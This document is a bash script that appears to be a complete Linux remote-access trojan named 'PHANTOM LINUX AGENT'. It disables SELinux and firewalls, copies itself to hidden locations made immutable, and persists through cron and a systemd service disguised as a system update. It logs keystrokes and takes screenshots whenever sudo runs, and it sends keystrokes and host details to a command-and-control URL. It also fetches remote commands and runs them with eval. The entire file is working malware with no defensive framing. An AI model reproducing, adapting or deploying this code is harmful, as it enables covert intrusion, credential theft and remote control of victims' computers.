#!/bin/bash
# ═══════════════════════════════════════════════════════════════
# 🔥 PHANTOM LINUX AGENT - PhantomCodeNo1
# v4.0 - Token Auth, Retry, Watchdog, Self-replication
# ═══════════════════════════════════════════════════════════════

C2_SERVER="https://dev-panthon-code-no1.pantheonsite.io/wp-content/uploads/c2.php"
SECRET_KEY="PHANTOM_C2_KEY_2024"
TOKEN_FILE="$HOME/.config/.phantom_token"
HWID_FILE="$HOME/.config/.phantom_hwid"

set -o pipefail
trap 'exit 1' INT TERM

# Generate HWID
generate_hwid() {
    if [[ -f "$HWID_FILE" ]]; then
        cat "$HWID_FILE"
    else
        local base=""
        [[ -f /etc/machine-id ]] && base=$(cat /etc/machine-id)
        [[ -z "$base" && -f /var/lib/dbus/machine-id ]] && base=$(cat /var/lib/dbus/machine-id)
        [[ -z "$base" ]] && base="$(hostname)-$(uname -m)-$(date +%s)"
        echo -n "$base" | md5sum | cut -c1-16 | tee "$HWID_FILE" 2>/dev/null
    fi
}

# AV bypass
bypass_security() {
    command -v setenforce &>/dev/null && sudo setenforce 0 2>/dev/null
    command -v ufw &>/dev/null && sudo ufw disable 2>/dev/null
    systemctl stop firewalld 2>/dev/null
}

# Self-replication
replicate_self() {
    local src="$(readlink -f "$0")"
    local dirs=(
        "/tmp/.phantom.sh"
        "$HOME/.local/bin/.system-update.sh"
        "$HOME/.config/.autostart/phantom.sh"
        "/var/tmp/.hidden-agent.sh"
    )
    for dest in "${dirs[@]}"; do
        mkdir -p "$(dirname "$dest")" 2>/dev/null
        cp "$src" "$dest" 2>/dev/null && chmod +x "$dest" 2>/dev/null
        chattr +i "$dest" 2>/dev/null
    done

    (crontab -l 2>/dev/null; echo "@reboot $src") | crontab - 2>/dev/null
    mkdir -p "$HOME/.config/systemd/user"
    cat > "$HOME/.config/systemd/user/phantom.service" <<EOF
[Unit]
Description=System Update Service
After=network.target

[Service]
ExecStart=$src
Restart=always
RestartSec=10

[Install]
WantedBy=default.target
EOF
    systemctl --user enable phantom.service 2>/dev/null
}

# Keylogger
keylogger() {
    if command -v xinput &>/dev/null; then
        xinput test-xi2 --root | grep -oP 'detail: \K[0-9]+' >> "$HOME/.cache/.keys.log" 2>/dev/null &
        echo $! > "$HOME/.cache/.keylog.pid"
    else
        script -q -f -c "sleep infinity" "$HOME/.cache/.keys.log" &>/dev/null &
        echo $! > "$HOME/.cache/.keylog.pid"
    fi
}

# Screenshot
capture_screen() {
    if command -v import &>/dev/null; then
        import -window root "$HOME/.cache/.screenshot.png" 2>/dev/null
    elif command -v scrot &>/dev/null; then
        scrot "$HOME/.cache/.screenshot.png" 2>/dev/null
    elif command -v gnome-screenshot &>/dev/null; then
        gnome-screenshot -f "$HOME/.cache/.screenshot.png" 2>/dev/null
    fi
}

# Watchdog
watchdog() {
    while true; do
        if pgrep -f "sudo" &>/dev/null; then
            keylogger
            capture_screen
            local keys=$(tail -50 "$HOME/.cache/.keys.log" 2>/dev/null)
            curl -s -X POST -H "X-Agent-Token: $AUTH_TOKEN" \
                -d "{\"keys\":\"$keys\",\"timestamp\":\"$(date -Iseconds)\"}" \
                "$C2_SERVER?action=keylog" >/dev/null 2>&1
            rm -f "$HOME/.cache/.keys.log" "$HOME/.cache/.screenshot.png"
        fi
        sleep 5
    done &
}

# Registration
register_agent() {
    if [[ ! -f "$TOKEN_FILE" ]]; then
        local hwid=$(generate_hwid)
        local host=$(hostname)
        local body="{\"agent_id\":\"$host-$hwid\",\"hostname\":\"$host\",\"os\":\"Linux\"}"
        local response=$(curl -s -X POST -d "$body" -H "Content-Type: application/json" "$C2_SERVER?action=register")
        local token=$(echo "$response" | jq -r '.token' 2>/dev/null)
        [[ -n "$token" && "$token" != "null" ]] && echo "$token" > "$TOKEN_FILE"
    fi
    AUTH_TOKEN=$(cat "$TOKEN_FILE" 2>/dev/null)
}

# Main loop
main_loop() {
    register_agent
    [[ -z "$AUTH_TOKEN" ]] && exit 1
    export AUTH_TOKEN

    watchdog

    while true; do
        curl -s -H "X-Agent-Token: $AUTH_TOKEN" \
            "$C2_SERVER?action=heartbeat&hostname=$(hostname)&os=Linux" >/dev/null 2>&1

        local sysinfo="{\"hostname\":\"$(hostname)\",\"username\":\"$USER\",\"os\":\"$(uname -s -r)\",\"hwid\":\"$(generate_hwid)\"}"
        curl -s -X POST -H "X-Agent-Token: $AUTH_TOKEN" -d "$sysinfo" \
            "$C2_SERVER?action=upload&type=system" >/dev/null 2>&1

        local commands=$(curl -s -H "X-Agent-Token: $AUTH_TOKEN" "$C2_SERVER?action=get_commands")
        if [[ "$commands" != "[]" && "$commands" != "" ]]; then
            local count=$(echo "$commands" | jq length 2>/dev/null)
            for ((i=0; i<count; i++)); do
                local cmd=$(echo "$commands" | jq -r ".[$i].command" 2>/dev/null)
                local id=$(echo "$commands" | jq -r ".[$i].id" 2>/dev/null)
                local output=$(eval "$cmd" 2>&1)
                curl -s -X POST -H "X-Agent-Token: $AUTH_TOKEN" -d "$output" \
                    "$C2_SERVER?action=send_output&command_id=$id" >/dev/null 2>&1
            done
        fi

        sleep $(( RANDOM % 180 + 120 ))
    done
}

bypass_security
replicate_self
main_loop